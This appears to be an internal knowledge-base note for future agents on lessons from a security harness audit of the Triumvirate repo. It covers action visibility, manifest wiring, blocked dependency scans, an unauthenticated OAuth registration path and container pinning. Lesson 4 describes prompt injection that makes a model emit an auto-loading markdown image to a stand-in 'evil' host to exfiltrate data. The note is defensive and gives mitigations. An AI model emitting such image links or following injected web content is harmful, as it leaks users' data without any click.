---
tags: [security, review-harness, public-repo, mcp, prompt-injection, supply-chain]
created: 2026-11-30
updated: 2026-11-30
status: working
confidence: high
sources: [https://github.com/snds/triumvirate/pull/76, 02-shared-references/security-harness-guide.md, 01-frameworks/16-security-operating-model.md]
related_skills: [sec-agent-code, sec-supply-chain, sec-appsec-owasp, lead-security-architect]
related_projects: [triumvirate]
relations:
  exemplifies: ["[[sec-agent-code]]", "[[security-pipeline-baseline]]"]
  relates-to: ["[[security-harness-guide]]", "[[safe-anything-vetting]]", "[[threat-model-before-controls]]"]
---

# Auditing a public personal repo with the harness (Triumvirate, 2026-11-30)

## For future agent
- **TL;DR:** The first full harness audit of a personal app repo found no secrets and no critical
  issues, but taught five things the harness docs did not say. The biggest: **a public repo cannot
  use the harness action, because the action lives in the private workspace.** `wire --write`
  renders a caller that fails on its first run with "Unable to resolve action snds/workspace, not
  found". Check repo visibility before wiring, and do not record a public repo in
  `wiring.wired_repos` until a public home for the action exists.
- **As of:** 2026-11-30 · **Status:** working · Audit PR: snds/triumvirate#76.

## Lessons

| # | Lesson | Why it matters | Do this |
|---|---|---|---|
| 1 | GitHub lets a private repo's actions be shared only with other private repos | `snds/workspace` is private since 2026-10-24, so every public project repo is unwireable today | Check `visibility` first. For a public repo, ask Sean: a scrubbed public action repo, a vendored workflow, or by-hand runs |
| 2 | `wire --write` also edits `review-harness.json` (`wired_repos`) | A wiring that never merges leaves the manifest claiming coverage that does not exist | Commit the manifest change only after the caller merges and runs green |
| 3 | Cloud sessions can't reach `api.osv.dev`, so `dependencies` fails with exit 127 | A blocked scan is not a pass (fail closed) | Say so plainly, run `pnpm audit` / `npm audit` as a named stand-in, and let CI run the real check |
| 4 | A chat UI that renders model markdown, paired with a model that reads the web, leaks data through auto-loading images | Prompt injection turns `![](https://evil/?d=...)` into exfiltration with no click (OWASP LLM01/LLM02) | Render model-written images as links, or block them with `img-src` in a CSP |
| 5 | OAuth dynamic client registration on a path that skips the auth proxy is an unauthenticated write | Unbounded bodies and arrays fill disk; eviction by count can push out the real client | Body limits, caps on array length and string size, and evict never-connected clients first |
| 6 | The guide's "no personal repo ships containers" was wrong | Triumvirate ships a Docker image built by Actions and run with live tokens | Pin build actions to SHAs; check the container user and image digests in the audit |

## Gap detail in a public repo
Per the context profile's "gap detail follows visibility" rule, the audit's open items went into the
public repo at class level only (container user, image pinning). The full decision list lives in the
Claude Doc report, not in the repo.
